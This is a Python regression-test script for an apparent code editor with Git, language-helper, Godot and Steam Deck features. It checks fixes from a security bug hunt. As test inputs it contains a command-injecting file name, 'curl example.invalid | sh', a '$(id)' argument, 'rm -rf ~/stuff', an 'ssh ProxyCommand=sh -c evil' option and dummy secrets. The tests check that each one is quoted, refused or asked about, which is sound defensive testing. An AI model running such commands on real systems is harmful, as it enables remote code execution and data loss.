#!/usr/bin/env python3
"""Forge, round twenty: the fixes from the bug hunt (docs/notes.md, "Forge: the bug hunt's findings"). Each check is
a finding: the case it described, and what Forge does now. Git is the real git; the shader baker and Godot are
used when they're here.
Usage: code_round20_test.py <kit root>   (not as root)"""
import json, os, shlex, stat, struct, subprocess, sys, tempfile, textwrap, time
from pathlib import Path

if os.geteuid() == 0:
    sys.exit("not as root")
UI = len(sys.argv) > 2 and sys.argv[2] == "ui"
home = sys.argv[3] if UI else tempfile.mkdtemp(prefix="code20-")
os.environ.update(HOME=home, XDG_CONFIG_HOME=home + "/config", XDG_CACHE_HOME=home + "/cache", XDG_DATA_HOME=home + "/data", QT_QPA_PLATFORM="offscreen",
                  HUGINN_SHOT_DELAY="900000", GIT_TERMINAL_PROMPT="0", XDG_RUNTIME_DIR=home + "/run",
                  GIT_AUTHOR_NAME="Astrid Berg", GIT_AUTHOR_EMAIL="astrid@example.com", GIT_COMMITTER_NAME="Astrid Berg", GIT_COMMITTER_EMAIL="astrid@example.com")
Path(home, "run").mkdir(mode=0o700, exist_ok=True)
SRC = sys.argv[1] if len(sys.argv) > 1 else "/src"
sys.path[:0] = [SRC + "/apps", SRC + "/shell"]
passed = failed = 0
T = Path(home)


def ok(what, cond, extra=""):
    global passed, failed
    passed, failed = (passed + 1, failed) if cond else (passed, failed + 1)
    print("ok  " if cond else "FAIL", what, "" if cond else str(extra)[:900], flush=True)


def put(path: Path, text: str) -> Path:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(textwrap.dedent(text).lstrip("\n"), encoding="utf-8")
    return path


def git(where, *args):
    return subprocess.run(["git", "-C", str(where)] + list(args), capture_output=True, text=True)


def repo(name: str, files: dict) -> Path:
    r = T / name
    for rel, text in files.items():
        put(r / rel, text)
    git(r, "init", "-q", "-b", "main")
    git(r, "add", "-A")
    git(r, "commit", "-q", "-m", "first")
    return r


if not UI:
    from PySide6.QtCore import QEventLoop, QTimer
    from PySide6.QtGui import QGuiApplication
    app = QGuiApplication.instance() or QGuiApplication(sys.argv[:1])

    def spin(ms=80):
        loop = QEventLoop()
        QTimer.singleShot(ms, loop.quit)
        loop.exec()

    def until(cond, ms=15000):
        end = time.monotonic() + ms / 1000
        while time.monotonic() < end:
            if cond():
                return True
            spin(50)
        return cond()

    import huginn_code as hcode
    import huginn_code_more as more
    import huginn_vscode as vsc
    import huginn_extensions as hx
    from forge_core import godot_link as gl
    from forge_qml.godot_link_qt import GameLink
    from forge_core import godot_scene as gs
    import huginn_shader_preview as sp
    import huginn_remote_deck as rd
    import huginn_crash as hcrash
    import huginn_report as hrep
    import huginn_budgets as hb
    import huginn_code_tests as ct

    # ---------------------------------------------------------------- CR-1: Run's command and what it builds
    evil = 'x"; touch ' + str(T / "pwned") + '; echo ".py'
    line = hcode.run_command(None, str(T / evil), "Python")
    subprocess.run(["bash", "-c", line.replace("python3", "true", 1)], capture_output=True)
    ok("CR-1 a file named with quotes and ; is one word to the shell: nothing else runs", not (T / "pwned").exists() and shlex.split(line)[1] == str(T / evil), line)
    c_line = hcode.run_command(None, str(T / "game.c"), "C")
    out = shlex.split(c_line)[3]
    ok("…what C builds goes in a folder of your own, not a shared /tmp name", "/tmp/huginn-run" not in c_line and out.startswith(home + "/cache/huginn/forge-run/")
       and stat.S_IMODE(os.stat(Path(out).parent).st_mode) == 0o700, c_line)
    proj = T / "runproj"
    put(proj / ".huginn-run", "")
    (proj / ".huginn-run").write_bytes(b"echo \xff\n")
    ok("M-8 a .huginn-run that isn't UTF-8 doesn't break Run", "echo" in hcode.run_command(proj, "", ""))

    # ---------------------------------------------------------------- CR-2: the AI and files of secrets
    ai_proj = repo("aiproj", {"main.py": "print('hi')\n", ".env": "TOKEN=hunter2\n", "config/secrets.yaml": "k: v\n"})
    os.symlink(".env", ai_proj / "notes.txt")
    c = hcode.Code()
    c._client_for = lambda *a, **k: None
    said = []
    c.said.connect(lambda t, b=False: said.append(t))
    c.openFolder(str(ai_proj))
    pa = c._project
    pa._looked = set()                                        # (as a question to it starts)
    for asked in ("a\\.env", ".env ", "./.env", "notes.txt", "config/secrets.yaml"):
        got = pa._look("READ", asked, [100000])
        ok(f"CR-2 READ {asked!r}: left out, never sent", "left out" in got and "hunter2" not in got, got)
    ok("…an ordinary file is still read", "print('hi')" in pa._look("READ", "main.py", [100000]))

    # ---------------------------------------------------------------- H-2, H-3: commands a project brings
    asks = []
    c.askTrust.connect(lambda info: asks.append(dict(info)))
    put(ai_proj / ".huginn-run", "echo from-the-project\n")
    said.clear()
    c.run("")
    ok("H-2 the project's own Run command is shown and asked about first, not run", asks and asks[-1]["command"] == "echo from-the-project"
       and not any("Would run" in s for s in said), (asks, said))
    c.trustAnswer(True)
    ok("…allowed, it runs", any("Would run: echo from-the-project" in s for s in said), said)
    n = len(asks)
    c.run("")
    ok("…and next time without asking", len(asks) == n)
    put(ai_proj / ".huginn-run", "curl example.invalid | sh\n")
    c.run("")
    ok("…changed, it's asked about again", len(asks) == n + 1 and asks[-1]["command"] == "curl example.invalid | sh")
    c.trustAnswer(False)
    c.setRun("make game")
    n = len(asks)
    said.clear()
    c.run("")
    ok("…one you set yourself in Forge isn't asked about", len(asks) == n and any("Would run: make game" in s for s in said), (asks[n:], said))
    put(ai_proj / ".vscode/tasks.json", '{"version": "2.0.0", "tasks": [{"label": "pack", "type": "shell", "command": "tar", "args": [{"value": "$(id)", "quoting": "weak"}, "${file}"]}]}')
    c._build.refresh()
    task = next(t for t in c._build.tasks if t["id"] == "vscode:pack")
    ok("M-1 a \"weak\" argument is quoted strongly: $(…) stays words", "'$(id)'" in task["command"], task["command"])
    n = len(asks)
    c._build.run("vscode:pack")
    ok("H-2 a .vscode task is asked about, written as the file has it (${file} and all)", len(asks) == n + 1 and "${file}" in asks[-1]["command"] and c._build._proc is None, asks[-1:])
    c.trustAnswer(False)
    rows = [{"title": "Tidy", "run": "rm -rf ~/stuff", "ext": "x.y"}]
    c._ext_data = lambda: {"commands": rows}
    n = len(asks)
    c.runExtensionCommand(0)
    ok("H-3 an extension's command is shown whole before it first runs", len(asks) == n + 1 and asks[-1]["command"] == "rm -rf ~/stuff")
    c.trustAnswer(False)
    del c._ext_data
    put(ai_proj / ".vscode/launch.json", '{"configurations": [{"name": "bad", "type": "debugpy", "request": "launch", "program": "main.py", "args": "foo \'bar"}]}')
    try:
        got = vsc.launches(ai_proj, vsc.variables(ai_proj))
        ok("M-14 a launch.json with a quote left open is listed with why, not a crash", got and got[0]["kind"] == "" and "quote" in got[0]["why"], got)
    except ValueError as e:
        ok("M-14 a launch.json with a quote left open is listed with why, not a crash", False, e)

    # ---------------------------------------------------------------- H-4, H-5, H-6, M-7: Git and what's unsaved
    g = repo("gitproj", {"a.txt": "one\n", "b.txt": "two\n", "build/out.bin": "x\n"})
    c.openFolder(str(g))
    put(g / "a.txt", "one changed\n")
    put(g / "secret.key", "private\n")
    c.refreshGit()
    head = git(g, "rev-parse", "HEAD").stdout
    why = c.commit("tidy")
    ok("H-4 commit with nothing staged commits nothing, and says so", "Nothing is staged" in why and git(g, "rev-parse", "HEAD").stdout == head, why)
    ok("…the window knows it's nothing staged (it asks, naming them, before Commit All)", c.property("stagedCount") == 0 and len(c.property("changes")) == 2)
    ok("…Commit All, once asked, takes them all", c.commitAll("everything") == "" and "secret.key" in git(g, "show", "--name-only", "--format=", "HEAD").stdout)
    put(g / "a.txt", "on disk\n")
    c.refreshGit()
    c.openFile(str(g / "a.txt"))
    i = next(k for k, d in enumerate(c._docs) if d.path.endswith("a.txt"))
    c.edit(i, "typed here, not saved\n")
    why = c.discard("a.txt")
    ok("H-5 throwing away a file's changes refuses while its tab has unsaved work", "haven't saved" in why and c._docs[i].text == "typed here, not saved\n", why)
    c.edit(i, "on disk\n")
    c._docs[i].saved = "on disk\n"
    v0 = c._docs[i].version
    ok("…with nothing unsaved it goes back to the commit, the tab with it", c.discard("a.txt") == "" and (g / "a.txt").read_text() == "one changed\n"
       and c._docs[i].text == "one changed\n", (g / "a.txt").read_text())
    ok("…and what it held is in its earlier versions", any(more.history_read(str(g / "a.txt"), h["id"]) == "on disk\n" for h in more.history_list(str(g / "a.txt"))))
    ok("M-7 a tab read again tells its language helper (its version moves on, it's sent)", c._docs[i].version > v0 and i in c._pending)
    git(g, "branch", "other")
    c.edit(i, "unsaved again\n")
    put(g / "a.txt", "changed behind Forge's back\n")
    c._docs[i].mtime = 1.0
    why = c.switchBranch("other")
    ok("H-6 a branch switch with a tab that couldn't be saved doesn't happen", "couldn't be saved" in why and git(g, "branch", "--show-current").stdout.strip() == "main", why)
    ok("…and the tab keeps what was typed", c._docs[i].text == "unsaved again\n")
    ok("M-2 a branch name that's an option is refused", c.switchBranch("--orphan") == "That isn't a branch name." and c.deleteBranch("-D") == "That isn't a branch name.")
    c._docs[i].text = c._docs[i].saved = (g / "a.txt").read_text()

    # ---------------------------------------------------------------- H-7, H-17: Replace All
    r = repo("replproj", {"one.py": "speed = 1\nspeed += 2\n", "two.py": "speed = 3\n", "three.py": "nothing\n"})
    c.openFolder(str(r))
    c.openFile(str(r / "one.py"))
    k = next(n for n, d in enumerate(c._docs) if d.path.endswith("one.py"))
    c.search("speed", True, False, True)
    until(lambda: not c._searching)
    ready, told = [], []
    c.replaceReady.connect(ready.append)
    c.replaceDone.connect(told.append)

    def look(*a):
        ready.clear()
        c.replacePreview(*a)
        until(lambda: not c.replacing["phase"])
        return ready[-1] if ready else {}

    def do():
        told.clear()
        c.replaceAll()
        until(lambda: told)
        return told[-1] if told else {"title": "", "rows": []}
    pv = look("speed", "velocity", True, False, True)
    ok("H-17 Replace All says first how many places, in how many files, how many not open", pv["places"] == 3 and pv["files"] == 2 and pv["closed"] == 1, pv)
    ok("H-7 a replacement naming a group the pattern hasn't: nothing changes anywhere", look("sp(e)ed", r"\2", True, True, False) == {}
       and any("a group the pattern doesn't have" in s for s in said) and (r / "two.py").read_text() == "speed = 3\n")
    v0 = c._docs[k].version
    look("speed", "velocity", True, False, True)
    n = do()["title"]
    ok("…otherwise every place, counted as it really changed", n == "Replaced 3 places in 2 files" and (r / "two.py").read_text() == "velocity = 3\n" and c._docs[k].text == "velocity = 1\nvelocity += 2\n", n)
    ok("…an open file changes in its tab (a version on, its helper told), not on disk", c._docs[k].version > v0 and k in c._pending and (r / "one.py").read_text().startswith("speed"))
    ok("…a closed one saved, with what it held kept", any(more.history_read(str(r / "two.py"), h["id"]) == "speed = 3\n" for h in more.history_list(str(r / "two.py"))))
    c.search("velocity", True, False, True)
    until(lambda: not c._searching)
    c._docs[k].text = c._docs[k].saved
    (r / "two.py").write_text("velocity = 3  # changed elsewhere\n")
    n = look("velocity", "v", True, False, True) and do()
    n = n or told[-1]
    ok("…a closed file that changed on disk meanwhile isn't written over, and isn't counted", "changed elsewhere" in (r / "two.py").read_text()
       and any(x["name"] == "two.py" and "changed on disk" in x["note"] for x in n["rows"]), n)

    # ---------------------------------------------------------------- H-8: saving in a folder that takes no new files
    ro = T / "rofolder"
    put(ro / "keep.txt", "first\n")
    d = hcode.Doc(str(ro / "keep.txt"))
    d.load()
    os.chmod(ro, 0o555)
    d.text = "second\n"
    try:
        why = d.save(False)
    finally:
        os.chmod(ro, 0o755)
    ok("H-8 a file you may change in a folder you may not: written in place, what it held kept first", why == "" and (ro / "keep.txt").read_text() == "second\n"
       and any(more.history_read(str(ro / "keep.txt"), h["id"]) == "first\n" for h in more.history_list(str(ro / "keep.txt"))), why)
    ok("M-20 kept versions are yours alone", all(stat.S_IMODE(f.stat().st_mode) == 0o600 for f in more._history_dir(str(ro / "keep.txt")).glob("*.txt")))

    # ---------------------------------------------------------------- M-4, M-16, M-17: making and moving files
    mk = T / "mk"
    mk.mkdir()
    a1 = hcode.make_new(mk, "untitled.txt", "a")
    (mk / "untitled-2.txt").write_text("already here")
    a2 = hcode.make_new(mk, "untitled.txt", "b")
    ok("M-4 a new file never writes over one that's there: the next free name", a1.name == "untitled.txt" and a2.name == "untitled-3.txt"
       and (mk / "untitled-2.txt").read_text() == "already here")
    c.openFolder(str(r))
    outside = T / "outside"
    outside.mkdir()
    os.symlink(outside, r / "link")
    ok("M-16 Move To into a link that leads out of the project is refused", c.moveTo(str(r / "three.py"), str(r / "link")) == "That folder is outside this project."
       and (r / "three.py").exists() and not (outside / "three.py").exists())
    c2 = hcode.Code()
    c2._client_for = lambda *a, **k: None
    ok("M-17 a new file's name can't be a whole path", c2.create("", str(T / "evil.txt"), False) == "Give a name, not a whole path." and not (T / "evil.txt").exists())

    # ---------------------------------------------------------------- H-9, H-10: language helpers
    class FakeProc:
        def __init__(self, data):
            self.data, self.killed = data, False

        def readAllStandardOutput(self):
            d, self.data = self.data, b""
            return d

        def kill(self):
            self.killed = True

    lc = hcode.LspClient.__new__(hcode.LspClient)
    hcode.QObject.__init__(lc)
    lc._buf, lc._waiting, lc.root = b"", {}, T
    bad = [b"[1, 2]", b'"text"', b'{"method": "textDocument/publishDiagnostics", "params": {"diagnostics": [1, "x", {"range": 5}]}}', b'{"id": 3, "result": null}']
    lc.proc = FakeProc(b"".join(b"Content-Length: %d\r\n\r\n%s" % (len(m), m) for m in bad))
    try:
        lc._read()
        ok("H-9 messages of the wrong shape from a helper are passed over", lc._buf == b"")
    except Exception as e:                                   # noqa: BLE001
        ok("H-9 messages of the wrong shape from a helper are passed over", False, repr(e))
    lc.proc = FakeProc(b"Content-Length: %d\r\n\r\n" % (hcode.LSP_MAX + 1))
    lc._read()
    ok("…one bigger than any answer stops the helper", lc.proc.killed and lc._buf == b"")
    answered = []
    lc._waiting = {7: lambda r, e: answered.append(e)}
    lc.alive, lc.up = True, True
    stopped = []
    lc.stopped.connect(lambda: stopped.append(1))
    lc._gone()
    ok("H-10 a helper that stops answers every open question (none), and says it stopped", answered and answered[0]["message"] == "the helper stopped" and stopped)
    lc._waiting = {9: lambda r, e: answered.append(e)}
    lc._expire(9)
    ok("…a question it never answers times out", answered[-1]["message"] == "the helper didn't answer in time")
    c._docs.append(hcode.Doc(str(r / "one.py")))
    at_root = c._lsp_root(c._docs[-1]) if hasattr(c, "_lsp_root") else None      # (helpers are kept by folder and language)
    helper = (at_root, "Python") if at_root else "Python"
    c._servers[helper] = client = type("C", (), {"alive": False, "root": at_root})()
    started = []
    c._lsp_open = lambda d: started.append(d.path)
    c._helper_stopped("Python", client)
    ok("…one that stopped on its own is started again for the open files", helper not in c._servers and started)
    for _ in range(hcode.LSP_RESTARTS):
        c._servers[helper] = client
        c._helper_stopped("Python", client)
    ok("…and after a few times it's left off, with why", helper in c._servers and c._servers[helper] is None and c._server_note.get("Python") == "stopped")
    del c._lsp_open
    c._docs.pop()

    # ---------------------------------------------------------------- the game link (H-13, H-14, L-10, M-22)
    try:
        gl.decode(struct.pack("<II", gl.PACKED_INT32, 0xFFFFFFFF))
        ok("H-13 a packed array longer than its message: a LinkError, nothing made for it", False)
    except gl.LinkError:
        ok("H-13 a packed array longer than its message: a LinkError, nothing made for it", True)
    except MemoryError:
        ok("H-13 a packed array longer than its message: a LinkError, nothing made for it", False, "MemoryError")
    ok("…a real one still reads", gl.decode(gl.encode([1, 2])) == [1, 2])
    link = GameLink()
    link._tree_wanted = [lambda tree: None]
    link._drop()
    ok("H-14 what was asked of one game never reaches the next", link._tree_wanted == [])
    try:
        gl.read_tree([1, "Root", "Node", 5, "", 0, 0])
        ok("L-10 a scene tree cut short is refused, not read askew", False)
    except gl.LinkError:
        ok("L-10 a scene tree cut short is refused, not read askew", True)
    try:
        gl.read_profile_frame([1, 0.016, 0.01, 0.002, 0, 0.003, 0, 10, 5], {})
        ok("M-22 a profile frame cut short is refused", False)
    except gl.LinkError:
        ok("M-22 a profile frame cut short is refused", True)

    # ---------------------------------------------------------------- the shader preview (H-15, M-30, M-31, P-10)
    shader = "shader_type canvas_item;\nuniform samplerCube sky;\nuniform sampler2D tiles[4];\nuniform float u_custom = 1.0;\n#include \"res://common.gdshaderinc\"\nvoid fragment() {\n  COLOR = texture(sky, vec3(UV, 1.0)) * u_custom;\n}\n"
    glsl = sp.translate(shader, "fragment")
    ok("H-15 every kind of sampler is declared as itself", "uniform samplerCube u_sky;" in glsl and "uniform sampler2D u_tiles[4];" in glsl, glsl[:600])
    notes = sp.notes_of(shader)
    ok("…and what the preview can't feed is said on its line, as a note", any(n["line"] == 1 and "samplerCube" in n["message"] for n in notes)
       and any(n["line"] == 2 and "array" in n["message"] for n in notes))
    ok("M-31 an #include is said, on its line", any(n["line"] == 4 and "#include" in n["message"] for n in notes))
    ok("M-30 the preview's own lines are numbered apart from yours", glsl.startswith("#version 450\n#line 100000\n") and "\n#line 200000\n" in glsl)
    qsb = sp.qsb_path()
    if qsb:
        _v, _f, errs = sp.errors_of(shader, Path(tempfile.mkdtemp(dir=home)), 1, qsb)
        ok("…and with the real baker it compiles", errs == [], errs)
        bad_sh = "shader_type canvas_item;\nuniform float u_custom;\nvoid fragment() {\n  COLOR = vec4(u_custom + nope);\n}\n"
        _v, _f, errs = sp.errors_of(bad_sh, Path(tempfile.mkdtemp(dir=home)), 2, qsb)
        ok("P-10 your own u_ name stays as you wrote it in an error", errs and any("nope" in e["message"] for e in errs) and errs[0]["line"] == 3, errs)
    else:
        print("ok   (skipped: no shader baker here)")

    # ---------------------------------------------------------------- Steam Deck (H-16, M-32, M-33, M-34, L-16)
    real_probe, real_reach = rd.probe, rd.reachable
    rd.probe = lambda *a, **k: (_ for _ in ()).throw(rd.DeckError("steamdeck took too long to answer."))
    rd.reachable = lambda *a, **k: True
    side = c.decks
    side._pairing = {"host": "steamdeck", "user": "deck", "port": 22, "own": True, "since": time.time(), "trying": False, "text": ""}
    side._try_pairing()
    ok("H-16 a Deck that never answers: pairing ends with why, instead of waiting for ever", until(lambda: not side._pairing or "too long" in str(side._pairing), 5000), side._pairing)
    rd.probe, rd.reachable = real_probe, real_reach
    ok("M-34 the newest Proton by its number", rd.newest_proton(["/c/Proton 9.0 (Beta)", "/c/Proton 10.0", "/c/Proton - Experimental"]) == "/c/Proton 10.0")
    rd.RUNS.mkdir(parents=True, exist_ok=True)
    rd.run_file(Path(r)).write_text(json.dumps({"pid": os.getpid(), "started": 0}))
    ok("M-33 a run file older than the process with its number is no run", rd.active_run(r) is None)
    rd.run_file(Path(r)).write_text(json.dumps({"pid": os.getpid(), "started": time.time()}))
    ok("…one written by the process that's running still is", rd.active_run(r) is not None)
    key = T / "deckkey"
    subprocess.run(["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-f", str(key)], capture_output=True)
    os.chmod(key, 0o644)
    (key.with_name(key.name + ".pub")).unlink()
    rd.keypair(key)
    ok("L-16 a key others could read is made private again, its public half made again", stat.S_IMODE(key.stat().st_mode) == 0o600 and key.with_name(key.name + ".pub").is_file())
    base = rd.ssh_base({"host": "h", "options": ["UserKnownHostsFile=/x", "ProxyCommand=sh -c evil"]})
    ok("…ssh options from the Deck list: only where its key is kept", "UserKnownHostsFile=/x" in base and not any("ProxyCommand" in a for a in base))
    dproj = T / "deckproj"
    put(dproj / "project.godot", "config_version=5\n")
    os.symlink(T / "deckkey", dproj / "key.txt")
    ok("…a link out of the project isn't sent to the Deck", "key.txt" not in [f[0] for f in rd.project_files(dproj)])

    # ---------------------------------------------------------------- crashes (M-35, M-36, M-37, M-47)
    sc = hrep.Scrubber()
    text = sc("password=hunter22 GH_TOKEN=ghp_abcdefghijklmnopqrstuv https://astrid:pa55w0rd@git.example.com Unexpected token: Identifier")
    ok("M-36 a report hides passwords, tokens and addresses' passwords", "hunter22" not in text and "ghp_abc" not in text and "pa55w0rd" not in text
       and "Unexpected token: Identifier" in text, text)
    ok("…every piece of a crash read, one by one", hcrash._scrubbed({"a": ["password=xyz123"], "b": {"c": "api_key=abcdefghijklmnop"}}, sc) == {"a": ["password=[hidden]"], "b": {"c": "api_key=[hidden]"}})
    src = (Path(SRC) / "apps/huginn_crash.py").read_text()
    ok("M-35 cores go in a private folder made by chance, and gdb shows no argument values", "tempfile.mkdtemp(prefix=\"huginn-core-\"" in src and "set print frame-arguments none" in src)
    log = ("handle_crash: Program crashed with signal 11\nEngine version: Godot 4.7.2\nGDScript backtrace (most recent call first):\n    [0] old (res://old.gd:3)\n"
           "-- END OF GDSCRIPT BACKTRACE --\n" + "x\n" * 5 +
           "SCRIPT ERROR: Invalid call\nhandle_crash: Program crashed with signal 4\nEngine version: Godot 4.7.2\n[1] /lib/x.so(+0x1) [0x1]\n"
           "GDScript backtrace (most recent call first):\n    [0] hit (res://enemy.gd:6)\n-- END OF GDSCRIPT BACKTRACE --\n")
    got = hcrash.read_godot(log.split("\n"))
    ok("M-37 two crashes in a log: the last one is read, its script frames not taken as native ones", got and got["frames"][0]["file"] == "res://enemy.gd"
       and not any(f.get("file") == "res://enemy.gd" and f.get("native") for f in got["frames"]), got and got["frames"])
    cp = T / "crashproj"
    put(cp / "src/utils.cpp", "int x;\n")
    put(T / "lib/src/utils.cpp", "")
    ok("M-47 a library's own file that's there isn't taken for the project's", hcrash.place_of("/build-machine/game/src/utils.cpp", cp) == "src/utils.cpp"
       and hcrash.place_of(str(T / "lib/src/utils.cpp"), cp) == "")
    trx = T / "r.trx"
    trx.write_text('<?xml version="1.0"?><TestRun xmlns="http://microsoft.com/schemas/VisualStudio/TeamTest/2010"><Results>'
                   '<UnitTestResult testName="A" outcome="Passed" duration="90"/><UnitTestResult testName="B" outcome="Failed" duration="00:00:01.5"/></Results></TestRun>')
    got = ct.read_trx(trx.read_text())
    ok("M-38 a TRX duration of the wrong shape counts as no time; the rest still read", got.get("A", {}).get("status") == "passed" and got.get("B", {}).get("seconds") == 1.5, got)

    # ---------------------------------------------------------------- extensions and settings files (M-12, M-13, M-15)
    ok("M-13 only the registry's own addresses, on a dot", hx._allowed("https://open-vsx.org/x") and hx._allowed("https://cdn.open-vsx.org/x")
       and not hx._allowed("https://badopen-vsx.org/x") and not hx._allowed("http://open-vsx.org/x"))
    xd = T / "ext"
    xd.mkdir()
    pkg = T / "theme"
    put(pkg / "package.json", json.dumps({"name": "dusk", "publisher": "astrid", "version": "1.0.0", "contributes": {"themes": [{"label": "Dusk", "path": "dusk.json"}]}}))
    put(pkg / "dusk.json", '{"colors": {}}')
    first = hx.install(pkg, xd)
    os.symlink(T / "outside", xd / "astrid.other")
    put(T / "theme2/package.json", json.dumps({"name": "other", "publisher": "astrid", "contributes": {"themes": [{"label": "O", "path": "o.json"}]}}))
    put(T / "theme2/o.json", "{}")
    try:
        hx.install(T / "theme2", xd)
        ok("M-12 an extension won't install over a link", False)
    except ValueError:
        ok("M-12 an extension won't install over a link", (T / "outside").is_dir())
    again = hx.install(pkg, xd)
    ok("…installing again swaps it in whole", again["id"] == first["id"] and (xd / first["id"] / "dusk.json").is_file() and not any(p.name.startswith(".") for p in xd.iterdir()))
    ok("M-15 a comma before } inside a string stays", json.loads(vsc.strip_jsonc('{"k": "a,}", "l": [1,],}')) == {"k": "a,}", "l": [1]})

    # ---------------------------------------------------------------- scenes in Git (M-23 … M-28, L-15 kin)
    base = '[gd_scene format=3 uid="uid://a"]\n\n[node name="Main" type="Node2D"]\n\n[node name="Player" type="Sprite2D" parent="."]\nposition = Vector2(1, 1)\n'
    ours = base.replace('name="Player"', 'name="Hero"')
    theirs = base.replace("Vector2(1, 1)", "Vector2(5, 5)").replace('uid="uid://a"', 'uid="uid://b"')
    got = gs.merge3(base, ours, theirs)
    ok("M-26 renamed on one side (no unique ids), moved on the other: one node, both changes", got["text"].count("[node name=") == 2 and 'name="Hero"' in got["text"]
       and "Vector2(5, 5)" in got["text"], got["text"])
    ok("M-27 the header's uid changed on theirs comes in", 'uid="uid://b"' in got["text"])
    commented = base.replace("position = Vector2(1, 1)\n", "; the start \"spot\n position = Vector2(1, 1)\n").replace(" position", "position")
    sc2 = gs.Scene(commented)
    ok("M-24 a ; comment with a quote in it doesn't swallow the sections after it", len(sc2.nodes()) == 2, [n.get("name") for n in sc2.nodes()])
    edited = commented.replace("Vector2(1, 1)", "Vector2(2, 2)")
    got = gs.merge3(commented, commented, edited)
    ok("M-23 a comment inside a section survives a merge that rewrites it", '; the start "spot' in got["text"] and "Vector2(2, 2)" in got["text"], got["text"])
    dup = base + '\n[connection signal="hit" from="Player" to="." method="on_hit"]\n\n[connection signal="hit" from="Player" to="." method="on_hit" flags=3]\n'
    got = gs.merge3(dup, dup, dup.replace("Vector2(1, 1)", "Vector2(9, 9)"))
    ok("M-25 two connections alike but for their flags: both kept", got["text"].count("[connection") == 2, got["text"])
    gp = T / "godotproj"
    put(gp / "project.godot", "config_version=5\n")
    put(gp / "lamp.gd", "extends Node\nfunc on_flicker():\n\tpass\n")
    put(gp / "keeper.tscn", '[gd_scene load_steps=2 format=3]\n\n[ext_resource type="Script" path="res://lamp.gd" id="1"]\n\n[node name="Keeper" type="Node"]\n\n'
                            '[node name="Light" type="Node" parent="."]\nscript = ExtResource("1")\n')
    put(gp / "level.tscn", '[gd_scene load_steps=2 format=3]\n\n[ext_resource type="PackedScene" path="res://keeper.tscn" id="1"]\n\n[node name="Level" type="Node"]\n\n'
                           '[node name="Keeper2" parent="." instance=ExtResource("1")]\n\n[connection signal="ready" from="." to="Keeper2/Light" method="on_flicker"]\n')
    hits = gs.scene_refs(gp, "res://lamp.gd", "on_flicker")
    ok("M-28 a connection to a node inside an instanced scene is found for a rename", any(h["path"].endswith("level.tscn") and h["kind"] == "method" for h in hits), hits)

    # ---------------------------------------------------------------- budgets (L-19)
    put(gp / "budgets.toml", '[[budget]]\nscene = "res://level.tscn"\nnodes = -1\nmemory_mb = true\n')
    b0 = hb.read(gp)[0]
    ok("L-19 a negative cap is refused, a true/false one isn't a number", "nodes" not in b0["caps"] and "memory_mb" not in b0["caps"] and b0["problem"], b0)
    b1 = dict(b0, caps={"nodes": 100}, problem="")
    j = hb.judge(b1, [{"ms": 10.0, "functions": []}] * 200, {}, 10)
    ok("…a cap nothing measured fails, rather than passing unchecked", j["status"] == "failed" and "couldn't be checked" in j["message"], j)

    # ---------------------------------------------------------------- UI (a window of its own)
    proc = subprocess.run([sys.executable, __file__, SRC, "ui", home], capture_output=True, text=True, timeout=300)
    print(proc.stdout.rstrip())
    if proc.returncode and "Traceback" in proc.stderr:
        print(proc.stderr[-2000:])
    got = [ln for ln in proc.stdout.splitlines() if ln.startswith(("ok  ", "FAIL"))]
    passed += sum(1 for ln in got if ln.startswith("ok  "))
    failed += sum(1 for ln in got if ln.startswith("FAIL")) + (0 if any("no QML errors" in ln for ln in got) else 1)
    print(f"\n{passed} passed, {failed} failed")
    sys.exit(1 if failed else 0)

# ------------------------------------------------------------------------------------ the window
import huginn_code as hcode  # noqa: E402
from PySide6.QtCore import QMetaObject, QTimer, qInstallMessageHandler  # noqa: E402,F811
from PySide6.QtGui import QGuiApplication  # noqa: E402
qml_bad = []
qInstallMessageHandler(lambda kind, ctx, msg: qml_bad.append(msg) if "qml" in msg.lower() and ("Error" in msg or "TypeError" in msg or "ReferenceError" in msg) else None)
w = repo("uiproj", {"a.txt": "one\n", ".huginn-run": "echo hello from ui\n"})
put(w / "a.txt", "changed\n")


def items(item):
    for k in item.childItems():
        yield k
        yield from items(k)


def find(root, name):
    got = [k for k in items(root.contentItem()) if k.objectName() == name]
    vis = [k for k in got if k.isVisible()]
    return (vis or got or [None])[0]


def later(ms, fn):
    QTimer.singleShot(ms, fn)


def step1(engine):
    try:
        root = engine.rootObjects()[0]
        be = engine.rootContext().contextProperty("Backend")
        be._client_for = lambda *a, **k: None
        be.refreshGit()
        btn = find(root, "commitBtn")
        box = find(root, "commitBox")
        root.setProperty("gitView", "changes")
        if box is not None:
            box.setProperty("many", "tidy")
        root.setProperty("rail", "git")
        QMetaObject.invokeMethod(btn, "clicked")
        sheet = root.property("sheet")
        sheet = sheet.toVariant() if hasattr(sheet, "toVariant") else sheet
        ok("the window: Commit with nothing staged asks first, naming what would go in", isinstance(sheet, dict) and sheet.get("kind") == "sure"
           and "Commit all" in sheet.get("title", "") and "a.txt" in sheet.get("text", ""), sheet)
        root.grabWindow().save(str(Path(home) / "sure-commit.png"))
        root.setProperty("sheet", None)
        be.run("")
        later(400, lambda: step2(root, be))
    except Exception:                                        # noqa: BLE001
        import traceback
        traceback.print_exc()
        ok("the window", False)
        QGuiApplication.instance().quit()


def step2(root, be):
    try:
        sheet = root.property("sheet")
        sheet = sheet.toVariant() if hasattr(sheet, "toVariant") else sheet
        ok("…Run with the project's own command: the command shown whole, asked about", isinstance(sheet, dict) and sheet.get("kind") == "sure"
           and "echo hello from ui" in sheet.get("text", ""), sheet)
        line = find(root, "sureLine")
        ok("…the question's words fit its card", line is not None and line.isVisible() and line.height() > 20)
        root.grabWindow().save(str(Path(home) / "sure-trust.png"))
        root.setProperty("sheet", None)
        be.openFile(str(w / "a.txt"))
        root.setProperty("finding", True)
        later(500, lambda: step3(root))
    except Exception:                                        # noqa: BLE001
        import traceback
        traceback.print_exc()
        ok("the window", False)
        QGuiApplication.instance().quit()


def step3(root):
    try:
        close = find(root, "findClose")
        bar = find(root, "findBar")
        ok("M-39 the find bar has a close button, and fits the window", close is not None and close.isVisible() and bar.width() <= root.width() - 28)
        QMetaObject.invokeMethod(close, "clicked")
        ok("…which closes it", root.property("finding") is False)
        ok("…with no QML errors", not qml_bad, qml_bad[:3])
    except Exception:                                        # noqa: BLE001
        import traceback
        traceback.print_exc()
        ok("the window", False)
    QGuiApplication.instance().quit()


import huginn_app as ha  # noqa: E402


class E(ha.QQmlApplicationEngine):
    def load(self, *a):
        super().load(*a)
        QTimer.singleShot(1500, lambda: step1(self))


ha.QQmlApplicationEngine = E
